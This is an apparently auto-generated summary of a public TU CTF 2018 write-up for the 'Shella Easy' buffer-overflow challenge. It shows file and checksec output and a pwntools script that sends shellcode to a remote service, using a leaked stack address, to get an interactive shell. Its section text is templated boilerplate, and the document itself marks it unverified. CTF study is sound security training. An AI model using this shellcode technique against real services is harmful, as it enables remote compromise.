# Shella Easy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-23548CA0F14213C5`
> Repository: ByteBandits/writeups
> Original path: tu-ctf-2018/pwn/shella-easy/jaiverma/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/shella-easy/jaiverma/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Tu CTF 2018
**Difficulty:** 

## Description

Public tu ctf 2018 write-up for Shella Easy.

## Concept

Reproduce the documented solution for Shella Easy and recover the flag.

## Objective

Reproduce the documented solution for Shella Easy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/3 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python, pwntools, gdb, checksec, file, radare2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
vagrant@amy:~/share/shella_easy$ file shella-easy
shella-easy: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=38de2077277362023aadd2209673b21577463b66, not stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gdb-peda$ checksec
CANARY    : disabled
FORTIFY   : disabled
NX        : disabled
PIE       : disabled
RELRO     : Partial
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
from pwn import *

context(arch='i386', os='linux')
# p = process('./shella')
p = remote('{target_ip}', 12345)

p.recvuntil("Yeah I'll have a ")
leak = p.recvuntil(' ').strip()
leak = int(leak, 16)

shellcode = asm(shellcraft.i386.sh())
shellcode = shellcode.ljust(64, '\x90')
shellcode += p32(0xdeadbeef)
shellcode += 'a' * 8
shellcode += p32(leak)
p.send(shellcode)
p.interactive()
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `tu-ctf-2018/pwn/shella-easy/jaiverma/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/shella-easy/jaiverma/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
